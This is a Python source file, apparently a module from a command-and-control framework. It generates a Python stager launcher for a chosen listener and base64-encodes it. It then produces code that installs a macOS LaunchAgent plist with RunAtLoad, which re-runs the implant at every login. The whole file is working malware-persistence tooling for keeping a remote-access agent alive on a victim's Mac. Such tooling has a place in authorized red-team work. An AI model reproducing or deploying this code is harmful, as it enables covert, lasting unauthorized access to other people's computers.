import base64

from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        plist_name = context.params["PLISTName"]
        listener_name = context.params["Listener"]
        user_agent = context.params["UserAgent"]
        launcher = context.main_menu.stagergenv2.generate_launcher(
            listener_name,
            language="python",
            user_agent=user_agent,
        )
        launcher = launcher.removeprefix("echo ")
        launcher = launcher.removesuffix(" | python3 &")
        launcher = launcher.strip('"')

        # launchd ignores files without the suffix; the Label is conventionally
        # the file name without it.
        label = plist_name.removesuffix(".plist")
        plist_filename = f"{label}.plist"
        launcher_b64 = base64.b64encode(launcher.encode()).decode()

        # The interpreter is resolved on the agent and embedded as an absolute
        # path, because launchd gives agents a minimal PATH. The interpreter
        # running the agent is preferred; `shutil.which` (resolved against the
        # agent's PATH at install time) is the fallback for an embedded
        # interpreter, whose sys.executable is the host binary. plistlib
        # escapes the launcher code, which a hand-written XML string did not.
        return ModuleResult(
            data=f"""
import base64
import os
import plistlib
import shutil
import sys

def _is_python(path):
    return os.path.isfile(path) and os.access(path, os.X_OK) and os.path.basename(path).lower().startswith('python')

interpreter = sys.executable if _is_python(sys.executable) else shutil.which('python3')
if not interpreter:
    print('[!] No python3 interpreter found; persistence not installed')
    raise RuntimeError('no python3 interpreter found')
launch_dir = os.path.join(os.path.expanduser('~'), 'Library', 'LaunchAgents')
plist_path = os.path.join(launch_dir, {plist_filename!r})
launcher = base64.b64decode("{launcher_b64}").decode()

os.makedirs(launch_dir, exist_ok=True)
plist = {{
    'Label': {label!r},
    'ProgramArguments': [interpreter, '-c', launcher],
    'RunAtLoad': True,
}}
with open(plist_path, 'wb') as f:
    plistlib.dump(plist, f)
os.chmod(plist_path, 0o644)

print("\\n[+] Persistence has been installed: " + plist_path + " (interpreter " + interpreter + ")")
"""
        )
